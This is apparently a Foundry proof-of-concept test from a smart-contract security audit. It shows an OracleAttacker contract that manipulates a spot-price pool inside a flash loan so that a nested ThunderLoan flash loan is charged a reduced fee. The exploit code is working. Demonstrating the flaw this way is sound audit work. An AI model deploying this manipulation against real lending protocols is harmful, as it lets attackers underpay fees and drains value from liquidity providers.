// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import {Test, console} from "forge-std/Test.sol";
import {ERC20Mock} from "@openzeppelin/contracts/mocks/ERC20Mock.sol";
import {
    ERC1967Proxy
} from "@openzeppelin/contracts/proxy/ERC1967/ERC1967Proxy.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {ThunderLoan} from "../../src/protocol/ThunderLoan.sol";

/// Minimal x*y=k pool (0.3% swap fee) exposing the same price function as TSwap
contract MiniTSwapPool {
    IERC20 public immutable i_poolToken;
    IERC20 public immutable i_weth;
    uint256 public s_reserveToken;
    uint256 public s_reserveWeth;

    constructor(IERC20 poolToken, IERC20 weth) {
        i_poolToken = poolToken;
        i_weth = weth;
    }

    function addLiquidity(uint256 tokenAmount, uint256 wethAmount) external {
        i_poolToken.transferFrom(msg.sender, address(this), tokenAmount);
        i_weth.transferFrom(msg.sender, address(this), wethAmount);
        s_reserveToken += tokenAmount;
        s_reserveWeth += wethAmount;
    }

    function swapTokenForWeth(
        uint256 tokenIn
    ) external returns (uint256 wethOut) {
        uint256 tokenInWithFee = (tokenIn * 997) / 1000;
        wethOut =
            (s_reserveWeth * tokenInWithFee) /
            (s_reserveToken + tokenInWithFee);
        i_poolToken.transferFrom(msg.sender, address(this), tokenIn);
        s_reserveToken += tokenIn;
        s_reserveWeth -= wethOut;
        i_weth.transfer(msg.sender, wethOut);
    }

    function swapWethForToken(
        uint256 wethIn
    ) external returns (uint256 tokenOut) {
        uint256 wethInWithFee = (wethIn * 997) / 1000;
        tokenOut =
            (s_reserveToken * wethInWithFee) /
            (s_reserveWeth + wethInWithFee);
        i_weth.transferFrom(msg.sender, address(this), wethIn);
        s_reserveWeth += wethIn;
        s_reserveToken -= tokenOut;
        i_poolToken.transfer(msg.sender, tokenOut);
    }

    function getPriceOfOnePoolTokenInWeth() external view returns (uint256) {
        return (s_reserveWeth * 1e18) / s_reserveToken;
    }
}

contract MiniPoolFactory {
    mapping(address => address) public tokenToPool;

    function registerPool(address pool, address token) external {
        tokenToPool[token] = pool;
    }

    function getPool(address token) external view returns (address) {
        return tokenToPool[token];
    }
}

contract OracleAttacker {
    ThunderLoan thunderLoan;
    MiniTSwapPool pool;
    IERC20 tokenA;
    IERC20 weth;
    bool attacked;
    uint256 amountTwo;
    uint256 public feeOne;
    uint256 public feeTwo;

    constructor(
        ThunderLoan _thunderLoan,
        MiniTSwapPool _pool,
        IERC20 _tokenA,
        IERC20 _weth
    ) {
        thunderLoan = _thunderLoan;
        pool = _pool;
        tokenA = _tokenA;
        weth = _weth;
    }

    function attack(uint256 amountOne, uint256 _amountTwo) external {
        amountTwo = _amountTwo;
        thunderLoan.flashloan(address(this), tokenA, amountOne, "");
    }

    function executeOperation(
        address,
        uint256 amount,
        uint256 fee,
        address,
        bytes calldata
    ) external returns (bool) {
        address assetToken = address(thunderLoan.getAssetFromToken(tokenA));
        if (!attacked) {
            feeOne = fee;
            attacked = true;
            // 1. Dump tokenA into the pool -> tokenA price drops
            tokenA.approve(address(pool), amount);
            uint256 wethOut = pool.swapTokenForWeth(amount);
            // 2. Second flash loan priced with the manipulated oracle
            thunderLoan.flashloan(address(this), tokenA, amountTwo, "");
            // 3. Swap back and repay loan 1 (direct transfer: repay() reverts on nested loans)
            weth.approve(address(pool), wethOut);
            pool.swapWethForToken(wethOut);
            tokenA.transfer(assetToken, amount + fee);
        } else {
            feeTwo = fee;
            tokenA.transfer(assetToken, amount + fee);
        }
        return true;
    }
}

contract OracleManipulationTest is Test {
    ThunderLoan thunderLoan;
    MiniTSwapPool pool;
    MiniPoolFactory factory;
    ERC20Mock tokenA;
    ERC20Mock weth;
    address liquidityProvider = makeAddr("liquidityProvider");

    function setUp() public {
        tokenA = new ERC20Mock();
        weth = new ERC20Mock();

        // TSwap-like pool: 100 tokenA / 100 WETH (price 1)
        pool = new MiniTSwapPool(
            IERC20(address(tokenA)),
            IERC20(address(weth))
        );
        tokenA.mint(address(this), 100e18);
        weth.mint(address(this), 100e18);
        tokenA.approve(address(pool), 100e18);
        weth.approve(address(pool), 100e18);
        pool.addLiquidity(100e18, 100e18);

        factory = new MiniPoolFactory();
        factory.registerPool(address(pool), address(tokenA));

        ThunderLoan implementation = new ThunderLoan();
        ERC1967Proxy proxy = new ERC1967Proxy(address(implementation), "");
        thunderLoan = ThunderLoan(address(proxy));
        thunderLoan.initialize(address(factory));

        // LP deposits 1,000 tokenA
        thunderLoan.setAllowedToken(IERC20(address(tokenA)), true);
        tokenA.mint(liquidityProvider, 1000e18);
        vm.startPrank(liquidityProvider);
        tokenA.approve(address(thunderLoan), 1000e18);
        thunderLoan.deposit(IERC20(address(tokenA)), 1000e18);
        vm.stopPrank();
    }

    function test_oracleManipulationReducesFee() public {
        uint256 normalFee = thunderLoan.getCalculatedFee(
            IERC20(address(tokenA)),
            900e18
        );

        OracleAttacker attacker = new OracleAttacker(
            thunderLoan,
            pool,
            IERC20(address(tokenA)),
            IERC20(address(weth))
        );
        tokenA.mint(address(attacker), 10e18); // covers fees + swap costs

        attacker.attack(50e18, 900e18);

        console.log("Normal fee for 900 tokenA:   ", normalFee);
        console.log("Fee paid on loan 1 (50):     ", attacker.feeOne());
        console.log("Fee paid on loan 2 (900):    ", attacker.feeTwo());

        assertLt(attacker.feeTwo(), normalFee);
    }
}
